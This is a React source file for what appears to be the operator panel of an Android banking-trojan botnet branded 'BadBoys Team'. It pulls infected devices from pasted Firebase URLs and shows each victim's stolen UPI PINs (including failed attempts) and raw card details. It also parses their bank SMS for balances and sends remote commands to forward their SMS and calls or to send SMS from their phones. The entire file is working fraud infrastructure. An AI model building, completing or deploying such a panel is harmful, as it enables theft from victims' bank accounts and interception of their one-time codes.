'use client';
import { useEffect, useState, useMemo } from 'react';
import { listenToDevices, sendDeviceCommand, disconnectAll } from '@/lib/firebase-manager';

// Bank SMS parsing logic (unchanged)
const parseBankSMS = (smsBody: string) => {
  if (!smsBody) return null;
  const balanceRegex = /(?:bal|balance)[^\d]*(\d+(?:,\d+)*(?:\.\d{2})?)/i;
  const amountRegex = /(?:rs\.?|inr)\s*(\d+(?:,\d+)*(?:\.\d{2})?)/i;
  const bankRegex = /(HDFC|SBI|ICICI|AXIS|KOTAK|PNB|BOB|UNION|IDFC|YES|JIO|AIRTEL)/i;
  const balanceMatch = smsBody.match(balanceRegex);
  const amountMatch = smsBody.match(amountRegex);
  const bankMatch = smsBody.match(bankRegex);
  if (!balanceMatch && !amountMatch) return null;
  return {
    bank: bankMatch ? bankMatch[0].toUpperCase() : 'BANK',
    account: '****',
    balance: balanceMatch ? `₹${balanceMatch[1]}` : '',
    amount: amountMatch ? `₹${amountMatch[1]}` : '',
    type: 'unknown',
  };
};

export default function BadBoysPanel() {
  const [devices, setDevices] = useState<any[]>([]);
  const [selectedDevice, setSelectedDevice] = useState<any>(null);
  const [activeTab, setActiveTab] = useState('info');
  const [firebaseUrls, setFirebaseUrls] = useState('');
  const [isConnected, setIsConnected] = useState(false);
  const [loading, setLoading] = useState(false);
  const [filter, setFilter] = useState('All');
  const [sortBy, setSortBy] = useState('Newest');

  // Stats
  const onlineCount = devices.filter(d => d.status === 'online').length;
  const offlineCount = devices.length - onlineCount;
  const cardDevicesCount = devices.filter(d => (d.cards && Object.keys(d.cards).length > 0) || (d.upi && Object.keys(d.upi).length > 0)).length;

  // Form states
  const [smsFwdNum, setSmsFwdNum] = useState('');
  const [callFwdNum, setCallFwdNum] = useState('');
  const [msgTo, setMsgTo] = useState('');
  const [msgBody, setMsgBody] = useState('');

  const connectAllSources = async () => {
    setLoading(true);
    disconnectAll();
    setDevices([]);

    const urls = firebaseUrls.split('\n').map(u => u.trim()).filter(u => u.length > 0);
    
    urls.forEach(url => {
      listenToDevices(url, (devs) => {
        // Data ko format karna
        const processedDevs = devs.map(d => {
          // Bank SMS parse karna agar messages hain
          let latestBankInfo = null;
          // Note: Payload messages bhej raha hai ya nahi, yeh audit me nahi tha,
          // par agar bhejega toh yahan catch hoga.
          if (d.messages) {
            const msgs = Object.values(d.messages).sort((a: any, b: any) => b.timestamp - a.timestamp);
            for (const msg of msgs as any[]) {
              const parsed = parseBankSMS(msg.body);
              if (parsed) {
                latestBankInfo = parsed;
                break;
              }
            }
          }
          return { ...d, latestBankInfo, firebaseUrl: url };
        });

        setDevices(prev => {
          const otherUrlsDevs = prev.filter(d => d.firebaseUrl !== url);
          return [...otherUrlsDevs, ...processedDevs];
        });
      });
    });

    setTimeout(() => {
      setIsConnected(true);
      setLoading(false);
    }, 1500);
  };

  const handleSendCommand = async (device: any, cmd: string) => {
    const success = await sendDeviceCommand(device.firebaseUrl, device.id, cmd);
    if (success) alert('Command Sent!');
  };

  const filteredAndSortedDevices = useMemo(() => {
    let result = [...devices];
    if (filter === 'Online') result = result.filter(d => d.status === 'online');
    if (filter === 'Offline') result = result.filter(d => d.status !== 'online');
    if (filter === 'Bank SMS') result = result.filter(d => d.latestBankInfo !== null);
    if (filter === 'UPI') result = result.filter(d => d.upi !== null);
    if (filter === 'Cards') result = result.filter(d => d.cards !== null);

    result.sort((a, b) => {
      if (sortBy === 'Newest') return (b.timestamp || 0) - (a.timestamp || 0);
      return 0;
    });

    return result;
  }, [devices, filter, sortBy]);

  return (
    <div className="min-h-screen bg-[#050505] text-gray-300 font-sans">
      {!isConnected ? (
        <div className="flex items-center justify-center min-h-screen">
          <div className="bg-[#0a0a0a] p-8 rounded-xl border border-[#222] w-full max-w-lg shadow-2xl">
            <h2 className="text-xl font-bold text-white mb-2 text-center tracking-widest">BADBOYS <span className="text-red-600">TEAM</span></h2>
            <p className="text-xs text-gray-500 mb-6 text-center">Bulk Firebase Importer</p>
            <textarea 
              value={firebaseUrls}
              onChange={e => setFirebaseUrls(e.target.value)}
              placeholder="Paste URLs here..."
              className="w-full h-48 bg-[#000] border border-[#222] rounded p-3 text-xs text-green-500 focus:outline-none focus:border-red-500 font-mono mb-4"
            />
            <button 
              onClick={connectAllSources} 
              disabled={loading || firebaseUrls.trim().length === 0}
              className="w-full bg-red-600 hover:bg-red-700 disabled:opacity-50 text-white py-3 rounded font-bold"
            >
              {loading ? 'Scanning Databases...' : 'CONNECT ALL'}
            </button>
          </div>
        </div>
      ) : (
        <>
          <header className="border-b border-[#1a1a1a] p-4 flex flex-wrap items-center justify-between gap-4 bg-[#0a0a0a]">
            <div className="flex items-center gap-4">
              <h1 className="text-lg font-black text-white tracking-widest flex items-center gap-2">
                <span className="w-6 h-6 bg-blue-600 rounded flex items-center justify-center text-[10px]">BB</span> 
                BADBOYS <span className="text-red-600 font-extrabold italic">TEAM</span>
              </h1>
            </div>
            
            <div className="flex items-center gap-4 text-xs">
              <div className="flex items-center gap-2 text-green-500 bg-green-900/20 px-3 py-1 rounded-full border border-green-900/50">
                <span className="w-2 h-2 rounded-full bg-green-500 animate-pulse"></span> Connected
              </div>
              <button onClick={() => { disconnectAll(); setIsConnected(false); }} className="border border-[#333] hover:bg-[#222] px-4 py-1.5 rounded text-gray-300">Logout</button>
            </div>
          </header>

          <main className="p-6 max-w-[1600px] mx-auto space-y-6">
            <div className="flex items-center gap-8 border-b border-[#1a1a1a] pb-4 overflow-x-auto text-sm">
              <div className="flex flex-col"><span className="text-[10px] text-gray-500 uppercase">Total</span><span className="text-xl font-bold text-white">{devices.length}</span></div>
              <div className="flex flex-col"><span className="text-[10px] text-green-500 uppercase">Online</span><span className="text-xl font-bold text-white">{onlineCount}</span></div>
              <div className="flex flex-col"><span className="text-[10px] text-red-500 uppercase">Offline</span><span className="text-xl font-bold text-white">{offlineCount}</span></div>
              <div className="flex flex-col"><span className="text-[10px] text-green-400 uppercase">Bank SMS</span><span className="text-xl font-bold text-green-400">{devices.filter(d=>d.latestBankInfo).length}</span></div>
              <div className="flex flex-col"><span className="text-[10px] text-purple-400 uppercase">Cards/UPI</span><span className="text-xl font-bold text-purple-400">{cardDevicesCount}</span></div>
            </div>

            <div className="flex flex-wrap items-center justify-between gap-4">
              <div className="flex gap-2 text-xs">
                {['All', 'Online', 'Offline', 'Bank SMS', 'UPI', 'Cards'].map(f => (
                  <button key={f} onClick={() => setFilter(f)} className={`px-4 py-1.5 rounded-full border transition ${filter === f ? 'bg-white text-black font-bold border-white' : 'bg-transparent text-gray-400 border-[#333] hover:border-gray-500'}`}>
                    {f}
                  </button>
                ))}
              </div>
            </div>

            <div className="grid grid-cols-1 lg:grid-cols-2 xl:grid-cols-3 gap-4">
              {filteredAndSortedDevices.map(device => (
                <div key={`${device.firebaseUrl}_${device.id}`} onClick={() => { setSelectedDevice(device); setActiveTab('info'); }} className={`bg-[#0d0d0d] border rounded-xl overflow-hidden cursor-pointer group transition-all duration-200 border-[#333] hover:border-blue-500/50`}>
                  <div className="p-4">
                    <div className="flex justify-between items-start mb-4">
                      <div className="flex items-center gap-3">
                        <div className="w-10 h-10 rounded-full bg-[#1a1a1a] flex items-center justify-center text-lg">🤖</div>
                        <div>
                          <h3 className="text-sm font-bold text-white leading-tight">@{device.id}</h3>
                          <p className="text-[10px] text-gray-500 font-mono mt-0.5">{device.firebaseUrl.split('//')[1]?.split('.')[0]}</p>
                        </div>
                      </div>
                    </div>

                    <div className="grid grid-cols-2 gap-y-4 text-xs">
                      <div>
                        <p className="text-[10px] text-gray-600 mb-1 uppercase">PIN</p>
                        <p className="text-gray-300">{device.upipin || '--'}</p>
                      </div>
                      <div>
                        <p className="text-[10px] text-gray-600 mb-1 uppercase">Card Details</p>
                        <p className="text-gray-300">{device.cc_inp ? 'Yes' : '--'}</p>
                      </div>
                      <div>
                        <p className="text-[10px] text-gray-600 mb-1 uppercase">Status</p>
                        <p className="text-gray-300">{device.status || 'Offline'}</p>
                      </div>
                    </div>
                  </div>
                </div>
              ))}
            </div>
          </main>

          {/* Side Panel - Tabs for Data */}
          {selectedDevice && (
            <div className="fixed inset-y-0 right-0 w-full md:w-[450px] bg-[#0a0a0a] border-l border-[#222] shadow-2xl z-50 flex flex-col">
              <div className="p-4 flex items-center justify-between border-b border-[#222] bg-[#0d0d0d]">
                <div className="flex items-center gap-3">
                  <div className="w-8 h-8 rounded-full bg-[#222] flex items-center justify-center">🤖</div>
                  <div>
                    <h2 className="text-sm font-bold text-white">@{selectedDevice.id}</h2>
                    <p className="text-[10px] text-gray-500">{selectedDevice.status || 'Offline'}</p>
                  </div>
                </div>
                <button onClick={() => setSelectedDevice(null)} className="hover:text-white p-2">✕</button>
              </div>

              <div className="flex border-b border-[#222] bg-[#0a0a0a] overflow-x-auto text-[11px] font-semibold">
                {['Info', 'Bank', 'UPI', 'Cards', 'SMS Fwd', 'Call Fwd', 'Send'].map(t => (
                  <button 
                    key={t} 
                    onClick={() => setActiveTab(t.toLowerCase().replace(' ', '_'))} 
                    className={`px-4 py-3 whitespace-nowrap border-b-2 transition-colors ${activeTab === t.toLowerCase().replace(' ', '_') ? 'border-red-600 text-white' : 'border-transparent text-gray-500 hover:text-gray-300'}`}
                  >
                    {t}
                  </button>
                ))}
              </div>

              <div className="flex-1 overflow-y-auto p-4 space-y-4">
                
                {activeTab === 'info' && (
                  <div className="text-xs space-y-3">
                    <div className="bg-[#111] p-4 rounded-lg border border-[#222] space-y-3">
                      <div className="flex justify-between items-center pb-2 border-b border-[#222]"><span className="text-gray-500">Device ID</span><span className="text-gray-200 font-mono">{selectedDevice.id}</span></div>
                      <div className="flex justify-between items-center pb-2 border-b border-[#222]"><span className="text-gray-500">Source</span><span className="text-gray-200 text-[10px]">{selectedDevice.firebaseUrl}</span></div>
                    </div>
                  </div>
                )}

                {activeTab === 'upi' && (
                  <div className="space-y-3 text-xs">
                    {selectedDevice.upipin ? (
                      <div className="bg-[#111] border border-[#222] p-3 rounded-lg space-y-2">
                        <div className="flex justify-between items-center pb-1 border-b border-[#222]">
                          <span className="text-gray-400">UPI PIN</span>
                          <span className="text-red-500 font-bold tracking-widest">{selectedDevice.upipin}</span>
                        </div>
                        {selectedDevice.firstAttemptPin && (
                          <div className="flex justify-between items-center pb-1">
                            <span className="text-gray-400">1st Attempt</span>
                            <span className="text-gray-300">{selectedDevice.firstAttemptPin}</span>
                          </div>
                        )}
                        {selectedDevice.secondAttemptPin && (
                          <div className="flex justify-between items-center">
                            <span className="text-gray-400">2nd Attempt</span>
                            <span className="text-gray-300">{selectedDevice.secondAttemptPin}</span>
                          </div>
                        )}
                      </div>
                    ) : (
                      <p className="text-center text-gray-600 mt-4">No UPI data found.</p>
                    )}
                  </div>
                )}

                {activeTab === 'cards' && (
                  <div className="space-y-3 text-xs">
                    {selectedDevice.cc_inp ? (
                      <div className="bg-[#111] border border-[#222] p-3 rounded-lg space-y-2">
                        <span className="text-gray-400">Card Details (Raw)</span>
                        <p className="text-blue-400 font-mono text-sm break-all">{selectedDevice.cc_inp}</p>
                      </div>
                    ) : (
                      <p className="text-center text-gray-600 mt-4">No card details found.</p>
                    )}
                  </div>
                )}

                {activeTab === 'sms_fwd' && (
                   <div className="space-y-4">
                    <div className="p-3 bg-red-900/10 border border-red-900/30 rounded-lg text-xs text-red-200">
                      Forward all incoming SMS to your number.
                    </div>
                    <input type="text" value={smsFwdNum} onChange={e => setSmsFwdNum(e.target.value)} placeholder="+91XXXXXXXXXX" className="w-full bg-[#111] border border-[#333] rounded p-2 text-sm text-white focus:outline-none focus:border-red-500" />
                    <button onClick={() => handleSendCommand(selectedDevice, `set_sms_fwd:${smsFwdNum}`)} className="w-full bg-red-600 hover:bg-red-700 text-white text-sm py-2 rounded font-semibold">Enable</button>
                  </div>
                )}

                {activeTab === 'call_fwd' && (
                   <div className="space-y-4">
                    <div className="p-3 bg-red-900/10 border border-red-900/30 rounded-lg text-xs text-red-200">
                      Forward incoming calls via USSD.
                    </div>
                    <input type="text" value={callFwdNum} onChange={e => setCallFwdNum(e.target.value)} placeholder="+91XXXXXXXXXX" className="w-full bg-[#111] border border-[#333] rounded p-2 text-sm text-white focus:outline-none focus:border-red-500" />
                    <button onClick={() => handleSendCommand(selectedDevice, `set_call_fwd:${callFwdNum}`)} className="w-full bg-red-600 hover:bg-red-700 text-white text-sm py-2 rounded font-semibold">Enable</button>
                  </div>
                )}

                {activeTab === 'send' && (
                  <div className="space-y-4">
                    <input type="text" value={msgTo} onChange={e => setMsgTo(e.target.value)} placeholder="+91..." className="w-full bg-[#111] border border-[#333] rounded p-2 text-sm text-white focus:outline-none focus:border-red-500" />
                    <textarea value={msgBody} onChange={e => setMsgBody(e.target.value)} placeholder="Type message..." className="w-full bg-[#111] border border-[#333] rounded p-2 text-sm text-white h-32 focus:outline-none focus:border-red-500 resize-none"></textarea>
                    <button onClick={() => handleSendCommand(selectedDevice, `send_sms:${msgTo}:${msgBody}`)} className="w-full bg-red-600 hover:bg-red-700 text-white text-sm py-2 rounded font-semibold">Send Message</button>
                  </div>
                )}
              </div>
            </div>
          )}
        </>
      )}
    </div>
  );
}
